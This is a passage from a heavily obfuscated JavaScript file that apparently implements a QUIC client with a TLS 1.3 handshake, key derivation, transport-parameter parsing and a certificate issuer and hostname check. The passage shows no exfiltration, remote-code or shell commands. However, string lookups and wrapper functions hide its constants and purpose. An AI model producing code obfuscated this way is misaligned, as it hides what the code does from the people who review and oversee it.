        };
    if (f[kp(0x8cc)](b[kp(0x77b)], f[kp(0x16f)](c, 0x4) + a0bY))
        return null;
    const g = a[kp(0xf6d)](b[kp(0x1b8)](f[kp(0x16f)](c, 0x4), f[kp(0x16f)](c + 0x4, a0bY))), h = Buffer[kp(0x877)](b);
    h[0x0] ^= f[kp(0x743)](g[0x0], d ? 0xf : 0x1f);
    const j = f[kp(0x16f)](h[0x0] & 0x3, 0x1);
    for (let l = 0x0; f['yMdee'](l, j); l++) {
        h[f[kp(0x16f)](c, l)] ^= g[f['tTqok'](0x1, l)];
    }
    let k = 0x0;
    for (let m = 0x0; f[kp(0x8cc)](m, j); m++) {
        k = f[kp(0x16f)](f['TNnQh'](k, 0x100), h[f[kp(0xa7c)](c, m)]);
    }
    return [
        h[kp(0x1b8)](0x0, f[kp(0xa37)](c, j)),
        k
    ];
}
function a0cp(a, b, c) {
    const kq = a0dc, d = {
            'NuLeX': function (j, k) {
                return j + k;
            },
            'wxXIf': function (j, k) {
                return j - k;
            },
            'urFxh': function (j, k) {
                return j << k;
            },
            'cztRO': function (j, k) {
                return j(k);
            },
            'musFT': function (j, k) {
                return j | k;
            },
            'LEsnO': function (j, k) {
                return j & k;
            },
            'rRQxY': function (j, k) {
                return j(k);
            },
            'AlKUE': function (j, k) {
                return j << k;
            },
            'RPvFk': function (j, k) {
                return j(k);
            },
            'gSwGK': function (j, k) {
                return j <= k;
            },
            'WdLQr': function (j, k) {
                return j + k;
            },
            'rWRKy': function (j, k) {
                return j << k;
            },
            'XoPbS': function (j, k) {
                return j >= k;
            },
            'CEPrr': function (j, k) {
                return j << k;
            },
            'DMPjW': function (j, k) {
                return j(k);
            }
        }, f = d[kq(0xfba)](BigInt(a), 0x1n), g = d[kq(0x84f)](d[kq(0xf2d)](0x1n, d['cztRO'](BigInt, b)), 0x1n);
    let h = d['musFT'](d[kq(0x1d8)](f, ~g), d['rRQxY'](BigInt, c));
    const i = d[kq(0xbc1)](0x1n, d[kq(0x3b7)](BigInt, d[kq(0x84f)](b, 0x1)));
    if (d[kq(0x678)](d[kq(0x2f8)](h, i), f))
        h += d[kq(0x4db)](0x1n, d[kq(0x80a)](BigInt, b));
    else
        h > f + i && d[kq(0xa03)](h, d[kq(0xc0f)](0x1n, BigInt(b))) && (h -= 0x1n << d['DMPjW'](BigInt, b));
    return d['rRQxY'](Number, h);
}
function a0cq(a) {
    const kr = a0dc, b = {
            'GxCPA': function (j, k) {
                return j - k;
            },
            'ylbCH': function (j, k) {
                return j + k;
            },
            'whdPR': function (j, k) {
                return j - k;
            },
            'TuXxD': function (j, k) {
                return j >= k;
            },
            'YlNhd': function (j, k) {
                return j - k;
            },
            'TRBtw': function (j, k) {
                return j - k;
            },
            'hanhb': function (j, k) {
                return j - k;
            }
        }, c = new a0cb();
    c[kr(0xc1b)](a0c6[kr(0x814)]);
    const d = a[kr(0xb3a)]()[kr(0xc7d)]((j, k) => j[kr(0xed8)] - k[kr(0xed8)]), f = d[b['GxCPA'](d[kr(0x77b)], 0x1)], g = b[kr(0xc39)](b['ylbCH'](f[kr(0xed8)], f[kr(0x77b)]), 0x1);
    c[kr(0x9af)](g), c['varint'](0x0), c[kr(0x9af)](b[kr(0xc39)](d[kr(0x77b)], 0x1)), c['varint'](b['whdPR'](g, f['start']));
    let h = f[kr(0xed8)];
    for (let j = b['whdPR'](d[kr(0x77b)], 0x2); b[kr(0xa1b)](j, 0x0); j--) {
        const k = d[j], l = b[kr(0xc39)](k[kr(0xed8)] + k['length'], 0x1);
        c[kr(0x9af)](b[kr(0x55a)](b[kr(0xdae)](h, l), 0x2)), c[kr(0x9af)](b[kr(0xffd)](l, k['start'])), h = k['start'];
    }
    return c[kr(0xb87)]();
}
function a0cr(a) {
    const ks = a0dc, b = {
            'AuypT': function (k, l) {
                return k - l;
            },
            'EPFmj': function (k, l) {
                return k - l;
            },
            'FooCL': function (k, l) {
                return k + l;
            },
            'nbHWt': function (k, l) {
                return k - l;
            },
            'EADtz': function (k, l) {
                return k / l;
            }
        }, c = a[ks(0xf58)](), d = a[ks(0xf58)](), f = a['number'](), g = a['number'](), h = [{
                'start': c - g,
                'length': g + 0x1
            }];
    let j = b[ks(0x10f6)](c, g);
    for (let k = 0x0; k < f; k++) {
        const l = a[ks(0xf58)](), m = a[ks(0xf58)](), n = b['EPFmj'](b[ks(0x3f8)](j, l), 0x2);
        h['push']({
            'start': b[ks(0x3f8)](n, m),
            'length': b[ks(0xc42)](m, 0x1)
        }), j = b[ks(0x10aa)](n, m);
    }
    return h['ackDelay'] = b['EADtz'](d, 0x3e8), h;
}
function a0cs(a) {
    const kt = a0dc, b = {
            'KPonq': function (f, g) {
                return f > g;
            },
            'KZfNF': function (f, g) {
                return f < g;
            },
            'qgDmU': function (f, g) {
                return f === g;
            },
            'AFYlZ': function (f, g) {
                return f === g;
            },
            'FCqwU': function (f, g) {
                return f === g;
            },
            'GdwsN': function (f, g) {
                return f + g;
            }
        }, c = {}, d = new a0cc(a);
    while (b[kt(0xb86)](d[kt(0x5a8)], 0x0)) {
        const f = Number(d[kt(0x9af)]()), g = d[kt(0xf58)]();
        if (b[kt(0x8fe)](d[kt(0x5a8)], g))
            break;
        const h = d['bytes'](g);
        if (b[kt(0xfa0)](h[kt(0x77b)], 0x1) || b[kt(0x2cd)](h[kt(0x77b)], 0x2) || h[kt(0x77b)] === 0x4 || b[kt(0x4e8)](h[kt(0x77b)], 0x8)) {
            let i = 0x0;
            for (const j of h) {
                i = b[kt(0x996)](i * 0x100, j);
            }
            c[f] = i;
        } else
            c[f] = Buffer[kt(0x877)](h);
    }
    return c;
}
function a0ct(a) {
    const ku = a0dc, b = {
            'pshil': function (d, f) {
                return d === f;
            }
        }, c = new a0cb();
    for (const [d, f] of a) {
        let g;
        if (Buffer['isBuffer'](f))
            g = f;
        else
            b[ku(0x509)](f, !![]) ? g = Buffer[ku(0xd72)](0x0) : g = a0c9(f);
        c[ku(0x9af)](d), c[ku(0x9af)](g['length']), c[ku(0x18f)](g);
    }
    return c[ku(0xb87)]();
}
function a0cu(a, b) {
    const kv = a0dc, c = Buffer['alloc'](0x4);
    return c[0x0] = a, c[kv(0x6ff)](b[kv(0x77b)], 0x1, 0x3), Buffer[kv(0x10da)]([
        c,
        b
    ]);
}
function a0cv(a, b) {
    const kw = a0dc, c = Buffer[kw(0xd72)](0x4);
    return c['writeUInt16BE'](a, 0x0), c['writeUInt16BE'](b[kw(0x77b)], 0x2), Buffer['concat']([
        c,
        b
    ]);
}
class a0cw {
    constructor(a, b, c) {
        const kx = a0dc, d = {
                'XLSKh': kx(0x183),
                'aOzIm': kx(0xc93),
                'ihqpX': kx(0xdbf),
                'mAkgq': 'start',
                'eVPdA': kx(0xa5e),
                'AqGkX': kx(0xefe)
            }, f = d['XLSKh']['split']('|');
        let g = 0x0;
        while (!![]) {
            switch (f[g++]) {
            case '0':
                this[kx(0xc9f)] = a;
                continue;
            case '1':
                this['keyPair'] = a0k[kx(0xd4e)](kx(0xe02));
                continue;
            case '2':
                this[kx(0xfd3)] = a0k[kx(0xd4e)]('ec', { 'namedCurve': d['aOzIm'] });
                continue;
            case '3':
                this[kx(0xfac)] = b;
                continue;
            case '4':
                this[kx(0x209)] = this[kx(0x26b)][kx(0x209)]['export']({
                    'type': kx(0xa5e),
                    'format': d['ihqpX']
                })[kx(0x1b8)](-0x20);
                continue;
            case '5':
                this[kx(0xfc)] = 0x20;
                continue;
            case '6':
                this[kx(0xfef)] = null;
                continue;
            case '7':
                this[kx(0x25c)] = d[kx(0xaf0)];
                continue;
            case '8':
                this['parameters'] = c;
                continue;
            case '9':
                this['p256PublicKey'] = this[kx(0xfd3)]['publicKey'][kx(0x695)]({
                    'type': d[kx(0x1132)],
                    'format': kx(0xdbf)
                })[kx(0x1b8)](-0x41);
                continue;
            case '10':
                this[kx(0x88a)] = null;
                continue;
            case '11':
                this[kx(0x9bc)] = kx(0xd5d);
                continue;
            case '12':
                this['messages'] = [];
                continue;
            case '13':
                this[kx(0x3f3)] = d[kx(0x82c)];
                continue;
            case '14':
                this[kx(0xd6d)] = null;
                continue;
            }
            break;
        }
    }
    [a0dc(0x8c6)](a) {
        const ky = a0dc, b = {
                'iFFqX': function (f, g) {
                    return f === g;
                }
            }, c = a0k[ky(0xf3)](this[ky(0x9bc)]), d = b[ky(0xc4d)](a, undefined) ? this[ky(0xe62)] : this[ky(0xe62)][ky(0xb3a)](0x0, a);
        for (const f of d) {
            c[ky(0xb10)](f);
        }
        return c[ky(0xf11)]();
    }
    [a0dc(0x9bb)]() {
        const kz = a0dc, a = {
                'AWIjI': kz(0xe27),
                'jqNQh': function (p, q) {
                    return p + q;
                },
                'QLayQ': function (p, q) {
                    return p + q;
                },
                'kssjD': function (p, q) {
                    return p + q;
                },
                'TozKj': function (p, q) {
                    return p + q;
                },
                'RDOwE': function (p, q, r) {
                    return p(q, r);
                },
                'ojzOf': function (p, q, r) {
                    return p(q, r);
                },
                'bpGLg': function (p, q, r) {
                    return p(q, r);
                },
                'tJNLt': function (p, q, r) {
                    return p(q, r);
                },
                'fzNAr': function (p, q, r) {
                    return p(q, r);
                },
                'YlzZq': function (p, q) {
                    return p >> q;
                },
                'DDwKo': function (p, q) {
                    return p & q;
                },
                'PaBAJ': function (p, q, r) {
                    return p(q, r);
                },
                'ecOjN': kz(0xbaf)
            }, b = Buffer[kz(0x877)](this[kz(0xc9f)], a['AWIjI']), c = new a0cb()[kz(0xa3d)](a[kz(0x507)](b['length'], 0x3))[kz(0xc1b)](0x0)[kz(0xa3d)](b['length'])[kz(0x18f)](b)[kz(0xb87)](), d = new a0cb()['u16'](0x4)[kz(0xa3d)](0x1d)[kz(0xa3d)](0x17)[kz(0xb87)](), f = new a0cb()[kz(0xa3d)](0x8)[kz(0xa3d)](0x403)[kz(0xa3d)](0x804)[kz(0xa3d)](0x401)[kz(0xa3d)](0x807)[kz(0xb87)](), g = new a0cb()[kz(0xc1b)](0x2)[kz(0xa3d)](0x304)[kz(0xb87)](), h = new a0cb()[kz(0xa3d)](a[kz(0x10ae)](a[kz(0x7be)](0x4, this['publicKey'][kz(0x77b)]), a[kz(0x17c)](0x4, this[kz(0x19f)]['length'])))[kz(0xa3d)](0x1d)[kz(0xa3d)](this[kz(0x209)]['length'])[kz(0x18f)](this['publicKey'])[kz(0xa3d)](0x17)[kz(0xa3d)](this['p256PublicKey']['length'])['bytes'](this['p256PublicKey'])['build'](), i = Buffer[kz(0x10da)]([
                Buffer[kz(0x877)]([this[kz(0xfac)][kz(0x77b)]]),
                Buffer[kz(0x877)](this['alpn'], a['AWIjI'])
            ]), j = new a0cb()[kz(0xa3d)](i[kz(0x77b)])[kz(0x18f)](i)[kz(0xb87)](), k = new a0cb()[kz(0xc1b)](0x1)[kz(0xc1b)](0x1)[kz(0xb87)](), l = Buffer['concat']([
                a[kz(0x3eb)](a0cv, 0x0, c),
                a[kz(0x113e)](a0cv, 0xa, d),
                a['bpGLg'](a0cv, 0xd, f),
                a[kz(0xe15)](a0cv, 0x2b, g),
                a[kz(0x113e)](a0cv, 0x33, h),
                a[kz(0x1028)](a0cv, 0x10, j),
                a0cv(0x2d, k),
                a[kz(0xe15)](a0cv, 0xff01, Buffer[kz(0x877)]([0x0])),
                a[kz(0x3eb)](a0cv, 0x39, this[kz(0xa1e)])
            ]), m = Buffer[kz(0x877)]([
                0x0,
                0x4,
                0x13,
                0x1,
                0x13,
                0x2
            ]), n = Buffer[kz(0x10da)]([
                Buffer['from']([
                    0x3,
                    0x3
                ]),
                a0k[kz(0x28f)](0x20),
                Buffer[kz(0x877)]([0x0]),
                m,
                Buffer['from']([
                    0x1,
                    0x0
                ]),
                Buffer[kz(0x877)]([
                    a[kz(0xe76)](l[kz(0x77b)], 0x8) & 0xff,
                    a[kz(0x864)](l['length'], 0xff)
                ]),
                l
            ]), o = a[kz(0x77d)](a0cu, 0x1, n);
        return this[kz(0xe62)][kz(0x685)](o), this[kz(0x25c)] = a[kz(0xfb5)], o;
    }
    [a0dc(0x7c)](a) {
        const kA = a0dc, b = {
                'LDltH': function (d, f) {
                    return d < f;
                },
                'OSNbf': function (d, f) {
                    return d !== f;
                },
                'JJHCb': kA(0x6d4),
                'LTnng': function (d, f) {
                    return d + f;
                },
                'UOGFh': function (d, f) {
                    return d + f;
                }
            };
        if (b[kA(0xbb2)](a[kA(0x77b)], 0x4))
            return null;
        if (b['OSNbf'](a[0x0], 0x2))
            throw new Error(b[kA(0x3bf)]);
        const c = a[kA(0x702)](0x1, 0x3);
        if (b[kA(0xbb2)](a[kA(0x77b)], b[kA(0x101)](0x4, c)))
            return null;
        return a[kA(0x1b8)](0x0, b[kA(0x481)](0x4, c));
    }
    [a0dc(0xeb4)](a) {
        const kB = a0dc, b = {
                'lKaTL': function (p, q) {
                    return p < q;
                },
                'GdDzU': function (p, q) {
                    return p >= q;
                },
                'jlXMB': function (p, q) {
                    return p === q;
                },
                'tpyZx': function (p, q) {
                    return p >= q;
                },
                'WzHKi': function (p, q) {
                    return p >= q;
                },
                'neKTQ': function (p, q) {
                    return p === q;
                },
                'zqoyy': function (p, q) {
                    return p >= q;
                },
                'jFbbp': kB(0xa45),
                'BGNAM': 'unknown',
                'JLCOr': function (p, q) {
                    return p + q;
                },
                'HfSMn': 'edge\x20requested\x20a\x20HelloRetryRequest\x20(selected\x20group\x20',
                'zkbFY': '),\x20which\x20is\x20not\x20supported',
                'WkDfT': 'ServerHello\x20has\x20no\x20key_share',
                'JLTGV': kB(0xefe),
                'oASSM': 'sha384',
                'iWZVs': kB(0xe5b),
                'dTjZV': kB(0x940),
                'SqzYT': function (p, q, r, s) {
                    return p(q, r, s);
                },
                'WmUCr': function (p, q, r, s, t, u) {
                    return p(q, r, s, t, u);
                },
                'qzeBP': function (p, q, r, s, t, u) {
                    return p(q, r, s, t, u);
                },
                'nrpDa': kB(0x65e),
                'vgfJj': kB(0x59a),
                'YJRyT': kB(0x10d0)
            }, c = new a0cc(a['subarray'](0x4));
        c[kB(0xa3d)]();
        const d = c['bytes'](0x20), f = c[kB(0x18f)](c[kB(0xc1b)]()), g = c[kB(0xa3d)]();
        c['byte']();
        let h = null;
        const i = c[kB(0xa3d)]();
        let j = 0x0;
        while (b[kB(0xe4)](j, i) && b[kB(0xc83)](c[kB(0x5a8)], 0x4)) {
            const p = c['u16'](), q = c['u16'](), r = c['bytes'](q);
            j += 0x1;
            if (b['jlXMB'](p, 0x33) && b[kB(0xf1)](r['length'], 0x2)) {
                const s = new a0cc(r), t = s[kB(0xa3d)](), u = r[kB(0x77b)] >= 0x4 ? s['u16']() : 0x0;
                h = {
                    'group': t,
                    'key': u > 0x0 && b[kB(0xf78)](s[kB(0x5a8)], u) ? s[kB(0x18f)](u) : Buffer[kB(0xd72)](0x0)
                };
            } else {
                if (b['neKTQ'](p, 0x2b) && b[kB(0x6c7)](r[kB(0x77b)], 0x2)) {
                    if (r['readUInt16BE'](0x0) !== 0x304)
                        throw new Error(b[kB(0xef4)]);
                }
            }
        }
        if (d[kB(0x587)](a0bX)) {
            const v = b[kB(0x3ad)](h, null) ? b['BGNAM'] : b[kB(0xd7e)]('0x', h[kB(0xde3)][kB(0x1165)](0x10));
            throw new Error(b[kB(0xd7e)](b[kB(0x789)] + v, b[kB(0x10c4)]));
        }
        if (b[kB(0x9dc)](h, null))
            throw new Error(b[kB(0xca9)]);
        if (b['neKTQ'](g, 0x1301))
            this[kB(0x9bc)] = kB(0xd5d), this['hashLength'] = 0x20, this[kB(0x3f3)] = b[kB(0x21c)];
        else {
            if (b[kB(0x9dc)](g, 0x1302))
                this['hash'] = b[kB(0xd45)], this[kB(0xfc)] = 0x30, this[kB(0x3f3)] = b['iWZVs'];
            else
                throw new Error(b[kB(0xd7e)](b[kB(0x4b2)], g[kB(0x1165)](0x10)));
        }
        this[kB(0xe62)][kB(0x685)](a);
        const k = this[kB(0xc66)](h), l = Buffer[kB(0xd72)](this[kB(0xfc)]), m = b[kB(0xeb7)](a0cd, this[kB(0x9bc)], l, l), n = b[kB(0xeab)](a0cf, this[kB(0x9bc)], m, kB(0xf8c), a0k[kB(0xf3)](this[kB(0x9bc)])[kB(0xf11)](), this[kB(0xfc)]);
        this['handshakeSecret'] = b['SqzYT'](a0cd, this[kB(0x9bc)], n, k);
        const o = this[kB(0x8c6)]();
        return this[kB(0xc87)] = b[kB(0xd1c)](a0cf, this[kB(0x9bc)], this[kB(0xd9c)], b[kB(0xf2f)], o, this['hashLength']), this[kB(0x5da)] = b[kB(0xeab)](a0cf, this[kB(0x9bc)], this[kB(0xd9c)], b[kB(0x62c)], o, this['hashLength']), this[kB(0x25c)] = b[kB(0x5b4)], {
            'send': new a0cg(this[kB(0x9bc)], this[kB(0x3f3)], this['clientHandshakeSecret']),
            'recv': new a0cg(this[kB(0x9bc)], this[kB(0x3f3)], this[kB(0x5da)])
        };
    }
    [a0dc(0xc66)](a) {
        const kC = a0dc, b = {
                'hXZUq': function (g, h) {
                    return g === h;
                },
                'MmXbD': kC(0xb1b),
                'dzUtr': kC(0xc41),
                'TBDXB': function (g, h) {
                    return g === h;
                },
                'JNTTe': function (g, h) {
                    return g === h;
                },
                'FPzEP': kC(0xb6f),
                'xPnzP': function (g, h) {
                    return g + h;
                },
                'pzEpx': function (g, h) {
                    return g + h;
                },
                'Yggdp': 'der'
            };
        let c, d;
        if (a[kC(0xde3)] === 0x1d && b['hXZUq'](a['key'][kC(0x77b)], 0x20))
            c = this['keyPair']['privateKey'], d = Buffer['concat']([
                Buffer[kC(0x877)](b[kC(0x599)], b[kC(0xf6e)]),
                a[kC(0x1164)]
            ]);
        else {
            if (b['TBDXB'](a[kC(0xde3)], 0x17) && b[kC(0xeea)](a[kC(0x1164)][kC(0x77b)], 0x41) && b[kC(0xa10)](a[kC(0x1164)][0x0], 0x4))
                c = this[kC(0xfd3)]['privateKey'], d = Buffer[kC(0x10da)]([
                    Buffer[kC(0x877)](b['FPzEP'], 'hex'),
                    a[kC(0x1164)]
                ]);
            else
                throw new Error(b[kC(0x4cf)](b[kC(0x1aa)](b[kC(0x1aa)](b[kC(0x4cf)](kC(0x1041), a['group']), '\x20('), a[kC(0x1164)]['length']), kC(0x949)));
        }
        const f = a0k[kC(0xb5e)]({
            'key': d,
            'format': b[kC(0x9bd)],
            'type': 'spki'
        });
        return a0k[kC(0xe8e)]({
            'privateKey': c,
            'publicKey': f
        });
    }
    [a0dc(0x761)](a) {
        const kD = a0dc, b = {
                'JuqOl': function (u, v) {
                    return u === v;
                },
                'IDIfN': function (u, v) {
                    return u < v;
                },
                'yjPfb': function (u, v) {
                    return u >= v;
                },
                'OpfPs': function (u, v) {
                    return u === v;
                },
                'QByYY': function (u, v) {
                    return u(v);
                },
                'ZGZYW': kD(0xe27),
                'aEacA': function (u, v) {
                    return u === v;
                },
                'WTZWM': function (u, v) {
                    return u >= v;
                },
                'zUvbx': function (u, v) {
                    return u <= v;
                },
                'HvBHI': function (u, v) {
                    return u + v;
                },
                'YhNDO': function (u, v) {
                    return u <= v;
                },
                'zYXbk': function (u, v) {
                    return u + v;
                },
                'YjlRM': function (u, v) {
                    return u > v;
                },
                'bcxrF': function (u, v) {
                    return u + v;
                },
                'kezUO': function (u, v) {
                    return u + v;
                },
                'aAydm': function (u, v) {
                    return u + v;
                },
                'MoyDI': function (u, v) {
                    return u !== v;
                },
                'GNFgG': function (u, v) {
                    return u - v;
                },
                'oAALd': function (u, v, w, x, y, z) {
                    return u(v, w, x, y, z);
                },
                'SziGG': kD(0x10c),
                'BcXOT': function (u, v, w, x, y, z) {
                    return u(v, w, x, y, z);
                },
                'NfLxl': function (u, v, w, x, y, z) {
                    return u(v, w, x, y, z);
                },
                'HgVgM': function (u, v, w, x, y, z) {
                    return u(v, w, x, y, z);
                },
                'vmTWv': kD(0x604),
                'tIDNL': function (u, v, w, x, y, z) {
                    return u(v, w, x, y, z);
                },
                'HnqxH': kD(0x6f6),
                'WxOQr': 'complete'
            };
        this['messages']['push'](a);
        const c = a[0x0];
        if (b['JuqOl'](c, 0x8)) {
            const u = new a0cc(a[kD(0x1b8)](0x4)), v = u[kD(0xa3d)]();
            let w = 0x0;
            while (b[kD(0xf10)](w, v) && b[kD(0xc51)](u[kD(0x5a8)], 0x4)) {
                const x = u[kD(0xa3d)](), y = u[kD(0xa3d)](), z = u['bytes'](y);
                w += 0x1;
                if (b[kD(0xed1)](x, 0x39))
                    this['remoteParameters'] = b[kD(0x318)](a0cs, Buffer[kD(0x877)](z));
                else
                    b[kD(0xed1)](x, 0x10) && z[kD(0x77b)] >= 0x3 && (this[kD(0xfef)] = z[kD(0x1b8)](0x3)[kD(0x1165)](b[kD(0x65a)]));
            }
            return null;
        }
        if (b[kD(0x10d9)](c, 0xb)) {
            const A = a[kD(0x1b8)](0x4);
            if (b[kD(0x37b)](A['length'], 0x4)) {
                const B = 0x1 + A[0x0];
                if (b[kD(0x350)](b[kD(0x28c)](B, 0x3), A[kD(0x77b)])) {
                    const C = A[kD(0x702)](B, 0x3);
                    if (b['YhNDO'](b[kD(0x28c)](b[kD(0xb36)](B, 0x3), C), A[kD(0x77b)]) && C >= 0x3) {
                        const D = A['readUIntBE'](B + 0x3, 0x3);
                        b[kD(0x703)](D, 0x0) && b[kD(0x72f)](B + 0x6, D) <= A[kD(0x77b)] && (this[kD(0x88a)] = Buffer['from'](A['subarray'](b[kD(0x72f)](B, 0x6), b[kD(0xb70)](b[kD(0x76d)](B, 0x6), D))));
                    }
                }
            }
            return null;
        }
        if (c === 0xf || b[kD(0xe26)](c, 0x4))
            return null;
        if (b[kD(0x321)](c, 0x14))
            return null;
        const d = this[kD(0xe62)][b[kD(0x8e9)](this[kD(0xe62)][kD(0x77b)], 0x1)], f = d[kD(0x1b8)](0x4), g = this['transcript'](b[kD(0x8e9)](this[kD(0xe62)][kD(0x77b)], 0x1)), h = b[kD(0x3dc)](a0cf, this[kD(0x9bc)], this['serverHandshakeSecret'], b['SziGG'], Buffer['alloc'](0x0), this[kD(0xfc)]), i = a0k[kD(0xbc3)](this['hash'], h)['update'](g)[kD(0xf11)](), j = b[kD(0x10d9)](i[kD(0x77b)], f['length']) && a0k[kD(0xfb8)](i, f), k = b[kD(0x562)](a0cf, this[kD(0x9bc)], this[kD(0xc87)], b['SziGG'], Buffer[kD(0xd72)](0x0), this[kD(0xfc)]), l = this[kD(0x8c6)](), m = a0k[kD(0xbc3)](this[kD(0x9bc)], k)[kD(0xb10)](l)[kD(0xf11)](), n = a0cu(0x14, m), o = Buffer[kD(0xd72)](this[kD(0xfc)]), p = b[kD(0x6ee)](a0cf, this[kD(0x9bc)], this['handshakeSecret'], kD(0xf8c), a0k['createHash'](this[kD(0x9bc)])[kD(0xf11)](), this[kD(0xfc)]), q = a0cd(this[kD(0x9bc)], p, o), r = this[kD(0x8c6)]();
        this[kD(0xe62)]['push'](n);
        const s = b[kD(0x8a4)](a0cf, this[kD(0x9bc)], q, b[kD(0xde7)], r, this[kD(0xfc)]), t = b[kD(0x837)](a0cf, this[kD(0x9bc)], q, b[kD(0xfd0)], r, this[kD(0xfc)]);
        return this[kD(0x25c)] = b['WxOQr'], {
            'verified': j,
            'finished': n,
            'send': new a0cg(this[kD(0x9bc)], this['cipher'], s),
            'recv': new a0cg(this[kD(0x9bc)], this[kD(0x3f3)], t)
        };
    }
}
function a0cx(a) {
    const kE = a0dc, b = {
            'iTihX': 'dns:',
            'rNBRY': function (k, l) {
                return k === l;
            },
            'GfUTB': kE(0xbec),
            'dSXdN': function (k, l) {
                return k + l;
            },
            'bkwxg': kE(0x6bc),
            'lHIgh': function (k, l) {
                return k(l);
            },
            'csXkm': kE(0x1184),
            'sbkCq': function (k, l) {
                return k + l;
            },
            'VfHgU': 'issuer\x20O\x20mismatch:\x20',
            'sJmqu': kE(0xf27),
            'JjrYO': function (k, l) {
                return k + l;
            },
            'wrsrF': kE(0x115d),
            'TJdZI': kE(0xe52),
            'ARfYL': function (k, l) {
                return k + l;
            },
            'HGikD': function (k, l) {
                return k + l;
            },
            'YcfRR': function (k, l) {
                return k(l);
            }
        };
    if (!a || !a['length'])
        return kE(0x855);
    let c;
    try {
        c = new a0k[(kE(0x4c0))](a);
    } catch (k) {
        return b[kE(0x80e)](b[kE(0x1113)], k['message']);
    }
    const d = l => String(l || '')[kE(0xe3b)](/\\,/g, ','), f = b[kE(0x21f)](d, c['issuer']), g = b[kE(0x21f)](d, c['subject']);
    if (!f['includes'](b[kE(0xd6f)]))
        return b[kE(0x83a)](b[kE(0x6af)], f);
    if (!f['includes'](b[kE(0xf41)]))
        return b[kE(0xf56)]('issuer\x20OU\x20mismatch:\x20', f);
    if (!g[kE(0xc15)](b[kE(0x48b)]))
        return b[kE(0x1089)] + g;
    const h = b[kE(0x21f)](String, c[kE(0x823)] || '')[kE(0x136)](',')[kE(0xd29)](l => l['trim']()[kE(0x9f4)]()), i = kE(0xab5), j = h['some'](l => {
            const kF = kE;
            if (!l[kF(0x1071)](b[kF(0x2ca)]))
                return ![];
            const m = l[kF(0xb3a)](0x4);
            return b[kF(0x60d)](m, i) || m === b['GfUTB'] || m[kF(0x1071)]('*.') && i[kF(0x7f9)](m[kF(0xb3a)](0x1));
        });
    if (!j)
        return b[kE(0x720)](b[kE(0xdba)](kE(0x5b3), b['YcfRR'](String, c[kE(0x823)] || '')), ')');
    return null;
}
class a0cy {
    constructor(a, b, c) {
        const kG = a0dc, d = { 'mPIgG': '7|10|0|11|1|3|9|12|5|2|6|8|4' }, f = d[kG(0x292)][kG(0x136)]('|');
        let g = 0x0;
        while (!![]) {
            switch (f[g++]) {
            case '0':
                this[kG(0xcfc)] = c;
                continue;
            case '1':
                this[kG(0x336)] = 0x0;
                continue;
            case '2':
                this[kG(0xcb2)] = 0x0;
                continue;
            case '3':
                this[kG(0xff3)] = Buffer[kG(0xd72)](0x0);
                continue;
            case '4':
                this[kG(0xb5f)] = null;
                continue;
            case '5':
                this[kG(0x3cd)] = ![];
                continue;
            case '6':
                this[kG(0x1134)] = 0x0;
                continue;
            case '7':
                this[kG(0x349)] = a;
                continue;
            case '8':
                this[kG(0x1063)] = a[kG(0x1024)];
                continue;
            case '9':
                this[kG(0x64f)] = new a0cm();
                continue;
            case '10':
                this['id'] = b;
                continue;
            case '11':
                this[kG(0x6a5)] = new a0cl(a);
                continue;
            case '12':
                this[kG(0xe33)] = ![];
                continue;
            }
            break;
        }
    }
    ['write'](a, b) {
        const kH = a0dc, c = {
                'jVeUU': function (d, f) {
                    return d(f);
                }
            };
        this[kH(0x6a5)][kH(0xbf1)](a, c[kH(0xca8)](Boolean, b)), this[kH(0x349)]['markSendReady'](this);
    }
}
class a0cz {
    constructor(a) {
        const kI = a0dc, b = {
                'Xtbtd': kI(0x845),
                'HHlas': function (f, g) {
                    return f << g;
                },
                'ATSPa': function (f, g) {
                    return f * g;
                },
                'soqRQ': function (f, g) {
                    return f << g;
                },
                'EMfks': function (f, g) {
                    return f * g;
                },
                'MEwXi': function (f, g) {
                    return f << g;
                },
                'ZDjws': function (f, g) {
                    return f === g;
                }
            }, c = b[kI(0x3b6)][kI(0x136)]('|');
        let d = 0x0;
        while (!![]) {
            switch (c[d++]) {
            case '0':
                this[kI(0xc48)] = ![];
                continue;
            case '1':
                this['keys'] = [
                    null,
                    null,
                    null
                ];
                continue;
            case '2':
                this[kI(0x119e)] = a[kI(0x119e)] || 0x100;
                continue;
            case '3':
                this[kI(0xbf2)] = 0x0;
                continue;
            case '4':
                this['_stoppedFlag'] = ![];
                continue;
            case '5':
                this[kI(0xf0a)] = [
                    null,
                    null
                ];
                continue;
            case '6':
                this[kI(0x87)] = a[kI(0x87)] === undefined ? 0x3e8 : a[kI(0x87)];
                continue;
            case '7':
                this['peerToken'] = Buffer[kI(0xd72)](0x0);
                continue;
            case '8':
                this['rttvar'] = null;
                continue;
            case '9':
                this[kI(0x235)] = null;
                continue;
            case '10':
                this['ptoCount'] = 0x0;
                continue;
            case '11':
                this[kI(0x3e3)] = ![];
                continue;
            case '12':
                this[kI(0xc49)] = a['localMaxData'] || b[kI(0xa2)](0x1, 0x16);
                continue;
            case '13':
                this[kI(0xc03)] = Buffer[kI(0xd72)](0x0);
                continue;
            case '14':
                this[kI(0xa7e)] = Infinity;
                continue;
            case '15':
                this[kI(0x10e2)] = a[kI(0x10e2)] || 0x1 << 0x14;
                continue;
            case '16':
                this[kI(0xce)] = 0x3;
                continue;
            case '17':
                this[kI(0xa0c)] = this['initialWindow'];
                continue;
            case '18':
                this['appKeyPhase'] = 0x0;
                continue;
            case '19':
                this[kI(0xd7)] = 0x0;
                continue;
            case '20':
                this['connectionSent'] = 0x0;
                continue;
            case '21':
                this[kI(0x3c2)] = 0x0;
                continue;
            case '22':
                this[kI(0xa5c)] = 0xfa;
                continue;
            case '23':
                this[kI(0x3ac)] = 0x0;
                continue;
            case '24':
                this[kI(0x602)] = a[kI(0x602)] || function () {
                };
                continue;
            case '25':
                this[kI(0xe05)] = new a0cw(this[kI(0xc9f)], this[kI(0xfac)], this['localParameters']);
                continue;
            case '26':
                this[kI(0x741)] = 0x0;
                continue;
            case '27':
                this[kI(0x5b0)] = 0x0;
                continue;
            case '28':
                this[kI(0x6b8)] = a[kI(0x6b8)] || function () {
                };
                continue;
            case '29':
                this['maxWindow'] = b[kI(0x6aa)](this[kI(0x119e)], this[kI(0x625)]);
                continue;
            case '30':
                this[kI(0xfac)] = a[kI(0xfac)] || a0bU;
                continue;
            case '31':
                this['localStreamData'] = a['localStreamData'] || b[kI(0xfeb)](0x1, 0x14);
                continue;
            case '32':
                this[kI(0x964)] = {
                    'rx': 0x0,
                    'tx': 0x0,
